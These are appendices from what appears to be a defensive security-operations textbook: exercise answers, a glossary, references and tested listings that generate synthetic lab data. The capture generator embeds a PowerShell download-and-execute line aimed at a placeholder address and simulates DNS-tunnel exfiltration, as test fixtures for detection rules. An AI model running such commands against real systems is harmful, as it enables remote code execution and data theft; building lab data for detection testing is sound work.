5. *Tested:* we created a FAT32 image with two 6,000-byte files, deleted both, then wrote a new 3,000-byte file. The new file reused the first deleted file's directory entry, so that file could no longer even be listed by `fls`, while the second deleted file was still listed and `icat` recovered it with its original hash. Results depend on which directory entries and clusters the file system reuses, which is why investigators image media as early as possible and avoid writing to it.
6. Add a `head` command that prints the hash of the newest entry (the value the next entry would chain to), record it in the case ticket at each hand-over, and give `verify` an option `--expect-head HASH` that fails unless the newest entry's hash equals the recorded value. This detects an edit to the newest entry, and also detects someone who rewrites the whole log and recomputes every hash, because they cannot change the value already recorded outside the log. Signing each entry with a key the editor does not hold, or writing the log to write-once storage, achieves the same.

### Chapter 15

1. Detections must be shown to stay quiet during normal work; without normal activity you cannot measure false positives, and a rule that fires on everything is useless in production. Normal activity also gives hunting baselines meaning.
2. For example: a NAT or bridged network adapter left enabled on the VM; the hypervisor host forwarding or routing between the lab network and the home network; shared folders, clipboard sharing or USB passthrough; or a lab VM with a second network interface added for updates and never removed.
3. *Tested:* the cron file's creation and the `touch` were both recorded under the `persistence` key, but as `openat` calls by `bash` and `touch`, with no record of the timestamp change itself (the kernel's `utimensat` call did not appear in the audit trail on the test machine). So the result tells you that something touched a watched file, not that its time was falsified. To detect timestomping directly, audit the `utimensat` system call on sensitive paths, compare file timestamps with the time the audit records say the file was written, or use EDR telemetry.
4. Send a datagram with `socket.SOCK_DGRAM`. UDP has no handshake, so a datagram that is silently dropped and one that is delivered to a listening service that sends no reply look the same; you only learn something definite when an ICMP "port unreachable" comes back or the service answers. Treat a UDP "no error" as inconclusive and check the SIEM for the test message instead.
5. For example: a Wazuh all-in-one server with 6 GB, a Windows 11 workstation with 4 GB and an Ubuntu server with 2 GB, run together, leaving the rest for the host; build a domain controller and attacker VM too, but run them only when needed (for example the domain controller with 3 GB instead of the Ubuntu server). Chapters 2, 3 (with the domain controller), 5, 6, 8, 13 and 14 work well; network monitoring (Chapter 7 in a live sensor) needs more memory, though replaying captures through Suricata on the host still works.
6. The answer should show the rule or tool you added, the `purple_check.sh` output with T1027 now detected, and a measured event rate, for example by counting new audit or SIEM events per hour on an idle server before and after. Expect an all-`execve` audit rule to add hundreds or thousands of events per hour on a busy server; that is why many teams use EDR or Sysmon for Linux, which record process creation more efficiently and with richer context.

### Chapter 16

1. Restoring from backup: Recover. Tuning a SIEM rule: Detect. Keeping an asset inventory: Identify. Approving the security policy: Govern. Enforcing MFA: Protect.
2. The number mainly reflects how much internet background noise exists, which the organisation does not control; it rises and falls without telling leadership whether risk changed. A better metric for the same concern is internet exposure: the number of internet-facing services, and the percentage patched within the target time for known exploited vulnerabilities.
3. Make the key of the priority list `(technique, platform)` and add a `platform` column to each detection (Sigma rules already carry `logsource.product`). Count coverage per platform. With platforms added, T1027 is covered on Windows (the encoded PowerShell rule) and not covered on Linux, which matches Chapter 15's finding.
4. Compute `statistics.median` of triage minutes per rule and, if alert creation and pickup times are available, flag rules whose true positives waited more than four hours. A precise rule is still a problem if its alerts sit unread, which usually means it fires at a time nobody is watching, lands in the wrong queue or has too low a severity; precision without timely response protects nothing.
5. Example injects: (1) a supplier calls to ask why they have not been paid for an invoice your finance team says was paid last week; (2) finance finds that the supplier's bank details were changed by email two weeks ago, approved by a staff member; (3) the mailbox audit log shows an inbox rule hiding messages from the supplier; (4) the bank says the money left the receiving account two days ago; (5) another supplier reports receiving a similar request from the same mailbox. Questions should cover who calls the bank and when, whether law enforcement is told, whether personal data was exposed, and how payment verification will change.
6. The case should state the risk (backups deletable by an attacker with administrator rights, so ransomware could stop operations for weeks), the options (do nothing: risk remains; minimum: an offline copy rotated weekly, which leaves up to a week of data loss and slow restores; recommended: immutable backup storage with a retention lock and separate credentials, which removes deletion risk and supports faster recovery), the cost of each, and the decision requested. Back it with a tested restore time and any recent incident or near miss.
## Appendix B. Glossary

Terms already defined in the companion book *Cybersecurity Foundations* (such as encryption, hashing and TCP) are not repeated here.

| Term | Meaning |
| --- | --- |
| Allowlist | A list of things explicitly permitted; everything else is denied or flagged. |
| ASR rules | Attack Surface Reduction rules in Microsoft Defender that block risky behaviours such as Office applications starting child processes. |
| ATT&CK | MITRE's public knowledge base of adversary tactics and techniques, identified by IDs such as T1059.001. |
| auditd | The Linux audit daemon, which records system calls and file accesses matching configured rules. |
| Baseline | A documented secure configuration, or a record of normal behaviour, against which changes are compared. |
| BEC | Business email compromise: fraud carried out from or by impersonating a legitimate mailbox. |
| Beaconing | Malware contacting its command-and-control server at regular intervals. |
| Benign true positive | An alert where the rule matched exactly what it was written to find, but the activity was authorised. |
| Blast radius | How much an attacker can reach from one compromised account or machine. |
| Body file | The Sleuth Kit's text format of file timestamps, turned into a timeline by `mactime`. |
| Chain of custody | The documented history of an evidence item's collection, storage and handling. |
| CloudTrail | AWS's service that records API calls made in an account. |
| Compensating control | A control that reduces risk when the normal control, such as a patch, cannot be applied. |
| Conditional Access | Microsoft Entra ID's policy engine that decides how and whether a sign-in is allowed. |
| Containment | Actions that stop an incident spreading or causing further harm. |
| Correlation rule | A detection that matches a pattern across several events, such as failures followed by a success. |
| CSF | The NIST Cybersecurity Framework, organised into the functions Govern, Identify, Protect, Detect, Respond and Recover. |
| CVSS | Common Vulnerability Scoring System, rating a vulnerability's technical severity from 0 to 10. |
| Detection engineering | Designing, testing, deploying and maintaining detections as a disciplined, code-like process. |
| DMARC | An email authentication policy that tells receivers what to do with mail failing SPF and DKIM alignment. |
| Dwell time | The time between an attacker's first malicious activity and its detection. |
| ECS | Elastic Common Schema, a standard set of field names for log events. |
| EDR | Endpoint detection and response: agents that record endpoint activity and can isolate machines. |
| Egress filtering | Controlling outbound network traffic, not only inbound. |
| EPSS | Exploit Prediction Scoring System, estimating the probability that a vulnerability is exploited in the next 30 days. |
| Eradication | Removing every trace of an attacker's access and tools. |
| EVE JSON | Suricata's structured JSON event output (alerts, flows, DNS, HTTP and more). |
| False positive | An alert on activity that does not match what the rule intended to detect. |
| Forensic image | A bit-for-bit copy of a storage device, including unallocated space. |
| Hardening | Reducing a system's attack surface by removing, disabling and restricting what is not needed. |
| Hunting hypothesis | A specific, testable statement about attacker activity that a hunt sets out to confirm or rule out. |
| IaC | Infrastructure as code: cloud and server configuration written as files, such as Terraform. |
| Immutable backup | A backup that cannot be changed or deleted until its retention period ends, even by administrators. |
| Incident commander | The person who coordinates an incident response and makes or escalates decisions. |
| IOC | Indicator of compromise: an observable such as a hash, domain or IP address linked to malicious activity. |
| KEV | CISA's Known Exploited Vulnerabilities catalog. |
| KRBTGT | The Active Directory account whose key signs Kerberos tickets; reset twice after domain compromise. |
| LAPS | Local Administrator Password Solution: unique, rotated local admin passwords for each Windows machine. |
| Lateral movement | An attacker moving from one compromised system to others. |
| Living off the land | Attacker use of legitimate built-in tools, such as PowerShell or certutil, to avoid detection. |
| MDR | Managed detection and response: an external provider that monitors, investigates and often contains threats. |
| MTTD / MTTR | Mean time to detect and mean time to respond (or recover); report medians and outliers too. |
| NSM | Network security monitoring: collecting and analysing network traffic for signs of intrusion. |
| Order of volatility | Collecting the most short-lived evidence first, as set out in RFC 3227. |
| Phishing-resistant MFA | Authentication, such as FIDO2 security keys, that cannot be relayed through a fake site. |
| Playbook | A documented, step-by-step response to a specific type of incident. |
| Purple teaming | Attack simulation and defenders working together, checking detection for each technique. |
| Pyramid of Pain | David Bianco's model ranking indicators by how much pain it causes attackers when defenders use them. |
| Runbook | Instructions for triaging and handling a specific alert. |
| SBOM | Software bill of materials: a list of the components and dependencies in a piece of software. |
| SCP | Service Control Policy: an AWS Organizations guardrail limiting what principals in member accounts can do. |
| Segmentation | Dividing a network into zones with controlled traffic between them. |
| Severity | A rating of an incident's impact and urgency that sets the level of response. |
| Sigma | A vendor-neutral format for writing log detection rules, converted into SIEM queries. |
| SIEM | Security information and event management: a platform that collects, searches and alerts on logs. |
| SOAR | Security orchestration, automation and response: tools that automate enrichment and response steps. |
| SOC | Security operations centre: the team, processes and tools that monitor and respond to threats. |
| SPF / DKIM | Email authentication by sender IP list (SPF) and by cryptographic signature (DKIM). |
| Stacking | Counting how often values occur across many systems to find rare outliers. |
| STRIDE | Threat categories: spoofing, tampering, repudiation, information disclosure, denial of service, elevation of privilege. |
| Suricata | An open-source network intrusion detection and prevention engine. |
| Sysmon | A free Microsoft Sysinternals tool that logs detailed Windows activity such as process creation. |
| Tabletop exercise | A discussion-based walk-through of an incident scenario to test plans and decisions. |
| TAP / SPAN | A hardware device (TAP) or switch feature (SPAN) that copies network traffic to a sensor. |
| Tiering | Separating administrative accounts by the sensitivity of the systems they manage. |
| Timestomping | Changing file timestamps to hide when a file was created or modified. |
| Triage collection | A quick, scripted collection of the most useful volatile and system data from a live machine. |
| Volatility | The open-source memory forensics framework; also, how quickly evidence disappears. |
| Write blocker | A device that lets an analysis computer read a disk while preventing any writes to it. |
| YARA | A pattern-matching language for identifying files, used to classify malware and hunt. |
| Zeek | An open-source network analysis framework that writes detailed protocol logs. |
## Appendix C. References and Further Reading

Every address below was retrieved successfully on 23 December 2026. Standards and tools change; check for newer versions.

### Frameworks and standards

- NIST, *Incident Response Recommendations and Considerations for Cybersecurity Risk Management: A CSF 2.0 Community Profile*, SP 800-61 Revision 3, April 2025. https://csrc.nist.gov/pubs/sp/800/61/r3/final
- NIST, *The NIST Cybersecurity Framework (CSF) 2.0*, CSWP 29, February 2024. https://doi.org/10.6028/NIST.CSWP.29 (overview: https://www.nist.gov/cyberframework)
- NIST, *Guide to Integrating Forensic Techniques into Incident Response*, SP 800-86. https://csrc.nist.gov/pubs/sp/800/86/final
- NIST, *Secure Software Development Framework (SSDF)*, SP 800-218. https://csrc.nist.gov/pubs/sp/800/218/final
- NIST, *Zero Trust Architecture*, SP 800-207. https://csrc.nist.gov/pubs/sp/800/207/final
- Center for Internet Security, *CIS Critical Security Controls v8.1*. https://www.cisecurity.org/controls
- Center for Internet Security, *CIS Benchmarks*. https://www.cisecurity.org/cis-benchmarks
- ISO/IEC 27001:2022, *Information security management systems: Requirements*. https://www.iso.org/standard/27001
- D. Brezinski and T. Killalea, *Guidelines for Evidence Collection and Archiving*, RFC 3227, 2002. https://www.rfc-editor.org/rfc/rfc3227
- S. Kitterman, *Sender Policy Framework (SPF)*, RFC 7208, 2014. https://www.rfc-editor.org/rfc/rfc7208
- M. Kucherawy and E. Zwicky (eds.), *Domain-based Message Authentication, Reporting, and Conformance (DMARC)*, RFC 7489, 2015. https://www.rfc-editor.org/rfc/rfc7489
- OWASP, *Application Security Verification Standard*. https://owasp.org/www-project-application-security-verification-standard/

### Threat knowledge and vulnerability prioritisation

- MITRE ATT&CK. https://attack.mitre.org (for example Phishing, T1566: https://attack.mitre.org/techniques/T1566/)
- MITRE ATT&CK Navigator. https://mitre-attack.github.io/attack-navigator/
- MITRE D3FEND, a knowledge graph of defensive techniques. https://d3fend.mitre.org
- D. Bianco, "The Pyramid of Pain", 2013. https://detect-respond.blogspot.com/2013/03/the-pyramid-of-pain.html
- CISA, *Known Exploited Vulnerabilities Catalog*. https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- FIRST, *Exploit Prediction Scoring System (EPSS)*. https://www.first.org/epss/
- FIRST, *Common Vulnerability Scoring System (CVSS)*. https://www.first.org/cvss/

### Incident response and ransomware

- CISA and partners, *#StopRansomware Guide*. https://www.cisa.gov/stopransomware/ransomware-guide
- No More Ransom, free decryption tools and advice. https://www.nomoreransom.org
- AWS, *AWS Security Incident Response Guide*. https://docs.aws.amazon.com/whitepapers/latest/aws-security-incident-response-guide/welcome.html

### Platform hardening and identity

- Microsoft, *Windows LAPS overview*. https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview
- Microsoft, *Conditional Access overview*. https://learn.microsoft.com/en-us/entra/identity/conditional-access/overview
- Microsoft Sysinternals, *Sysmon*. https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon
- SwiftOnSecurity, *sysmon-config*. https://github.com/SwiftOnSecurity/sysmon-config
- O. Hartong, *sysmon-modular*. https://github.com/olafhartong/sysmon-modular
- CISOfy, *Lynis*. https://cisofy.com/lynis/
- Kubernetes, *Pod Security Standards*. https://kubernetes.io/docs/concepts/security/pod-security-standards/
- AWS, *AWS CloudTrail User Guide*. https://docs.aws.amazon.com/awscloudtrail/latest/userguide/cloudtrail-user-guide.html
- Bridgecrew (Prisma Cloud), *Checkov*. https://www.checkov.io
- OWASP Foundation, *CycloneDX* SBOM standard. https://cyclonedx.org

### Detection, monitoring and hunting

- SigmaHQ, *Sigma* rule format and rule repository. https://sigmahq.io
- Elastic, *Elastic Common Schema (ECS) reference*. https://www.elastic.co/guide/en/ecs/current/index.html
- OISF, *Suricata documentation*. https://docs.suricata.io
- *Zeek*. https://zeek.org
- *YARA documentation*. https://yara.readthedocs.io
- Wazuh, *Quickstart*. https://documentation.wazuh.com/current/quickstart.html
- Security Onion Solutions, *Security Onion documentation*. https://docs.securityonion.net
- Splunk, *About Splunk Free*. https://help.splunk.com/en/data-management/splunk-enterprise-admin-manual/9.4/configure-splunk-licenses/about-splunk-free

### Forensics

- Volatility Foundation, *Volatility 3 documentation*. https://volatility3.readthedocs.io
- B. Carrier, *The Sleuth Kit and Autopsy*. https://www.sleuthkit.org
- *plaso (log2timeline) documentation*. https://plaso.readthedocs.io
- Rapid7, *Velociraptor documentation*. https://docs.velociraptor.app
- Microsoft, *AVML (Acquire Volatile Memory for Linux)*. https://github.com/microsoft/avml
- E. Zimmerman, *Eric Zimmerman's tools*. https://ericzimmerman.github.io

### Labs, simulation and datasets

- Red Canary, *Atomic Red Team*. https://github.com/redcanaryco/atomic-red-team
- MITRE, *Caldera*. https://caldera.mitre.org
- Open Threat Research Forge, *Security-Datasets*. https://github.com/OTRF/Security-Datasets
- Splunk, *Boss of the SOC version 3 dataset*. https://github.com/splunk/botsv3
- B. Duncan, *malware-traffic-analysis.net*. https://www.malware-traffic-analysis.net
## Appendix D. How the Examples Were Tested

### Test environment

All runnable examples were executed on 22 and 23 December 2026 on an Ubuntu 24.04 (x86-64) virtual machine, with these versions:

| Tool | Version | Used in |
| --- | --- | --- |
| Python | 3.13 | Every script |
| OpenSSH server | 9.6p1 | Chapter 2 (`sshd -t` and `sshd -T`) |
| nftables | 1.0.9 | Chapters 2, 4, 13, 15 (`nft -c -f` checks; Chapter 15's ruleset was also loaded) |
| auditd | Ubuntu 24.04 package | Chapters 2 and 15 |
| Lynis | 3.0.9 | Chapter 2 |
| rsyslog (with GnuTLS) | 8.2312 | Chapter 5 (`rsyslogd -N1`) |
| Suricata | 7.0.3 | Chapter 7 and Appendix A |
| Scapy | 2.8.0 | Chapter 7 capture generator |
| sigma-cli / pySigma | 4.2.0 / 2.5.0, Splunk backend 3.3.0, Elasticsearch backend 2.3.0 | Chapter 6 and Appendix A |
| yara-python | 4.5.4 | Chapter 8 and Appendix A |
| Bandit / pip-audit | 1.9.4 / 2.10.1 | Chapter 10 |
| Checkov | 3.4.15 | Chapter 11 |
| PowerShell | 7.7.1 | Parser checks of Windows scripts (Chapters 3, 5, 13) |
| The Sleuth Kit, mtools, dosfstools | Ubuntu 24.04 packages | Chapter 14 |
| Volatility 3 | 2.28.2 | Chapter 14 (plugin names only) |

### What "tested" means for each kind of example

- **Scripts** were run against the sample data shown, and the output printed under each listing is the real output, sometimes shortened where marked.
- **Configuration files** were checked with the tool's own syntax checker (`sshd -t`, `nft -c`, `rsyslogd -N1`, `auditctl -R`, XML and YAML parsers), and in several cases loaded and exercised.
- **Detection rules** were tested against synthetic events or captures that should and should not match: Sigma rules with the Chapter 6 test runner and `sigma convert`, Suricata rules over generated packet captures, YARA rules over positive and negative samples.
- **Windows material** (PowerShell scripts, audit policy, Group Policy settings) was checked with the PowerShell parser for syntax but not run, because the test machine ran Linux. These listings are marked "not run here".
- **Cloud material** (Terraform, Kubernetes manifests, CloudTrail records) was checked with Checkov and parsers; nothing was deployed to a cloud account, and the CloudTrail records are synthetic, using AWS's documented example identifiers.
- **Synthetic data** (log files, process events, alerts, findings, incident registers) was generated for the book and contains no real people or organisations. Vulnerability identifiers of the form `EX-2026-0101` are illustrative, not real CVEs.

### Examples by chapter

| Chapter | Examples |
| --- | --- |
| 2 | `10-hardening.conf`, `nftables.conf`, `99-hardening.conf`, `hardening.rules`, `baseline_check.py`, Lynis run |
| 3 | `Test-EndpointBaseline.ps1`, `Export-ADUsers.ps1` (parser only), `ad_account_review.py` |
| 4 | `zones.nft`, `dmarc_check.py` |
| 5 | `60-forward.conf`, `chrony-snippet.conf`, `auth_to_json.py`, `sysmon-snippet.xml`, `audit-policy.ps1` (parser only) |
| 6 | Five Sigma rules, `sigma_mini.py`, `tests.yml`, `run_tests.py`, `bruteforce_detect.py` |
| 7 | `make_pcap.py`, `book.rules`, `beacon_detect.py`, `dns_tunnel_detect.py` |
| 8 | `stack_processes.py`, `linux_persistence_hunt.sh`, `hunting.yar`, `yara_scan.py` |
| 9 | `prioritise.py` |
| 10 | `app_vulnerable.py`, `app_fixed.py`, Bandit and pip-audit runs, `security.yml` (YAML parser only) |
| 11 | Terraform and Kubernetes examples with Checkov, `cloudtrail_triage.py` |
| 12 | `timeline.py` |
| 13 | `quarantine.nft`, `Invoke-Containment.ps1` (parser only), `verify_restore.py`, `ir_metrics.py` |
| 14 | `make_image.sh`, imaging and Sleuth Kit commands, `linux_triage.sh`, `custody.py`, Volatility plugin names |
| 15 | `purple_check.sh`, `lab_isolation_check.py`, `lab_host.nft` |
| 16 | `coverage.py`, `alert_quality.py`, `make_alerts.py` |

### Issues found while testing

Testing changed the book. Among the problems it caught: a Suricata rule whose message described the wrong behaviour (Chapter 7); a persistence hunt whose pattern for `nc` also matched an unrelated `chrony` script (Chapter 8); a `dd` command that silently padded a disk image (Chapter 14); a collection script that hashed its own log before finishing it (Chapter 14); an `ausearch` date format that matched nothing (Chapter 15); a full-path stacking report flooded by per-user installations and a Python address check that treated documentation ranges as private (Appendix A). Each fix is described where it occurs, because the same mistakes are easy to make in real work.

### Listing: `make_pcap.py` (Chapter 7)

This script builds the synthetic capture used in Chapter 7: a beacon, a PowerShell download, DNS tunnelling and background traffic. It uses Scapy and a fixed random seed, so it produces the same 2,068 packets every time.

```python
#!/usr/bin/env python3
"""make_pcap.py: build a synthetic capture for the Chapter 7 examples (lab use only)."""
import base64
import random

from scapy.all import DNS, DNSQR, DNSRR, IP, TCP, UDP, Ether, Raw, wrpcap

random.seed(42)
pkts = []
T0 = 1797930000.0          # 2026-12-22T09:00:00Z
MAC = dict(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")


def add(pkt, t):
    pkt.time = t
    pkts.append(pkt)


def tcp_session(t, cli, cport, srv, sport, request, response):
    """Full TCP session: handshake, one request, one response, FIN."""
    cs, ss = random.randint(1000, 2**31), random.randint(1000, 2**31)
    e = Ether(**MAC)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="S", seq=cs), t)
    add(e / IP(src=srv, dst=cli) / TCP(sport=sport, dport=cport, flags="SA", seq=ss, ack=cs + 1), t + 0.01)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="A", seq=cs + 1, ack=ss + 1), t + 0.02)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="PA", seq=cs + 1, ack=ss + 1) / Raw(request), t + 0.03)
    add(e / IP(src=srv, dst=cli) / TCP(sport=sport, dport=cport, flags="A", seq=ss + 1, ack=cs + 1 + len(request)), t + 0.04)
    add(e / IP(src=srv, dst=cli) / TCP(sport=sport, dport=cport, flags="PA", seq=ss + 1, ack=cs + 1 + len(request)) / Raw(response), t + 0.05)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="A", seq=cs + 1 + len(request), ack=ss + 1 + len(response)), t + 0.06)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="FA", seq=cs + 1 + len(request), ack=ss + 1 + len(response)), t + 0.07)
    add(e / IP(src=srv, dst=cli) / TCP(sport=sport, dport=cport, flags="FA", seq=ss + 1 + len(response), ack=cs + 2 + len(request)), t + 0.08)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="A", seq=cs + 2 + len(request), ack=ss + 2 + len(response)), t + 0.09)


def dns(t, cli, name, qtype="A", answer="93.184.215.14"):
    qid = random.randint(1, 65535)
    sport = random.randint(20000, 60000)
    e = Ether(**MAC)
    add(e / IP(src=cli, dst="10.0.20.53") / UDP(sport=sport, dport=53) /
        DNS(id=qid, rd=1, qd=DNSQR(qname=name, qtype=qtype)), t)
    rr = DNSRR(rrname=name, type=qtype, ttl=60, rdata=answer if qtype == "A" else "ok")
    add(e / IP(src="10.0.20.53", dst=cli) / UDP(sport=53, dport=sport) /
        DNS(id=qid, qr=1, rd=1, ra=1, qd=DNSQR(qname=name, qtype=qtype), an=rr), t + 0.02)


def http_get(host, path, ua):
    return (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\nAccept: */*\r\n\r\n").encode()


def http_ok(body):
    return (f"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n"
            f"Content-Length: {len(body)}\r\n\r\n").encode() + body


# 1. Beacon: laptop 10.0.10.25 calls 198.51.100.66 every 60 s (+/- 3 s) for an hour
t = T0 + 300
for _ in range(60):
    tcp_session(t, "10.0.10.25", random.randint(49152, 65000), "198.51.100.66", 8080,
                http_get("198.51.100.66", "/api/v2/status", "Mozilla/5.0"), http_ok(b"{}"))
    t += 60 + random.uniform(-3, 3)

# 2. Normal browsing from the same laptop: irregular sessions to many servers
for i in range(80):
    t = T0 + random.uniform(0, 3900)
    srv = f"93.184.{random.randint(1, 250)}.{random.randint(1, 250)}"
    tcp_session(t, "10.0.10.25", random.randint(49152, 65000), srv, 80,
                http_get(f"site{i}.example", "/", "Mozilla/5.0"), http_ok(b"<html></html>"))

# 2b. A management agent checking in with an internal server every 5 minutes (benign)
for k in range(13):
    tcp_session(T0 + 60 + k * 300, "10.0.10.25", random.randint(49152, 65000), "10.0.20.10", 443,
                b"\x16\x03\x01agent-checkin", b"\x16\x03\x03ok")

# 2c. A person returning to the same news site through the morning (irregular)
for k in range(15):
    tcp_session(T0 + random.uniform(0, 3900), "10.0.10.25", random.randint(49152, 65000), "93.184.1.1", 80,
                http_get("news.example", "/", "Mozilla/5.0"), http_ok(b"<html></html>"))

# 3. PowerShell script fetched over plain HTTP by another laptop
tcp_session(T0 + 1200, "10.0.10.40", 51515, "203.0.113.50", 80,
            http_get("203.0.113.50", "/files/update.ps1", "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.4648"),
            http_ok(b"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/a')"))

# 4. Normal DNS from several clients
for _ in range(150):
    dns(T0 + random.uniform(0, 3600), f"10.0.10.{random.randint(20, 60)}",
        random.choice(["www.example.com", "mail.example.org", "updates.example.net",
                       "cdn.example.com", "login.example.com", "intranet.corp.example"]))

# 5. DNS tunnelling: a file leaves 10.0.10.31 as base32 chunks in TXT queries
secret = bytes(random.getrandbits(8) for _ in range(1200))
chunks = base64.b32encode(secret).decode().rstrip("=").lower()
for n, i in enumerate(range(0, len(chunks), 50)):
    dns(T0 + 2000 + n * 0.5, "10.0.10.31", f"{chunks[i:i + 50]}.{n}.t.exfil-example.net", qtype="TXT")

pkts.sort(key=lambda p: p.time)
wrpcap("lab.pcap", pkts)
print(f"wrote {len(pkts)} packets")
```

### Listing: `make_image.sh` (Chapter 14)

```bash
#!/bin/sh
# make_image.sh: build the small FAT32 "USB stick" image used in Chapter 14 (no root or mounting needed).
set -eu
export MTOOLS_SKIP_CHECK=1 TZ=UTC
rm -f usb.img && mkdir -p content
printf 'Quarterly budget draft\nTotal: 1,204,000\n' > content/budget.txt
printf 'meeting notes - nothing interesting\n' > content/notes.txt
printf 'customer_id,email\n1001,ana@example.com\n1002,ben@example.com\n' > content/customers.csv
touch -d '2026-12-14 16:20:10' content/budget.txt
touch -d '2026-12-18 09:05:42' content/notes.txt
touch -d '2026-12-21 23:47:30' content/customers.csv
dd if=/dev/zero of=usb.img bs=1M count=34 status=none
mkfs.vfat -F 32 -n EVIDENCE -i 4e2a77c1 usb.img >/dev/null
mmd -i usb.img ::/export
mcopy -m -i usb.img content/budget.txt content/notes.txt ::/
mcopy -m -i usb.img content/customers.csv ::/export/
mdel -i usb.img ::/export/customers.csv
```

### Listing: `make_alerts.py` (Chapter 16)

```python
#!/usr/bin/env python3
"""make_alerts.py: generate the synthetic 90-day alert export used in Chapter 16 (seeded, repeatable)."""
import csv
import random
from datetime import datetime, timedelta

random.seed(16)
# rule: (alerts over 90 days, chance an alert is a true positive, median minutes to triage,
#        share of the other alerts that are benign true positives rather than false positives)
PROFILE = {
    "Office Application Spawns a Command Shell": (14, 0.43, 25, 0.3),
    "PowerShell Started With an Encoded Command": (610, 0.02, 6, 0.8),
    "Kerberos Service Ticket Requested With RC4 Encryption": (95, 0.0, 12, 0.9),
    "SSH Brute Force Followed by Successful Login": (6, 0.5, 30, 0.5),
    "Impossible Travel Sign-in": (240, 0.06, 15, 0.25),
    "New Inbox Forwarding Rule to External Domain": (21, 0.33, 18, 0.6),
    "Antivirus Detection Not Cleaned": (48, 0.71, 10, 0.2),
}
start = datetime(2026, 9, 21)
with open("alerts.csv", "w", newline="") as f:
    w = csv.writer(f)
    w.writerow(["alert_id", "created", "rule", "disposition", "triage_minutes"])
    n = 0
    for rule, (count, tp, minutes, benign) in PROFILE.items():
        for _ in range(count):
            n += 1
            when = start + timedelta(minutes=random.randrange(90 * 24 * 60))
            if random.random() < tp:
                disp = "true_positive"
            else:
                disp = "benign_true_positive" if random.random() < benign else "false_positive"
            mins = max(1, int(random.lognormvariate(0, 0.5) * minutes))
            w.writerow([f"AL-{n:05d}", when.isoformat(timespec="minutes"), rule, disp, mins])
print(f"wrote {n} alerts")
```


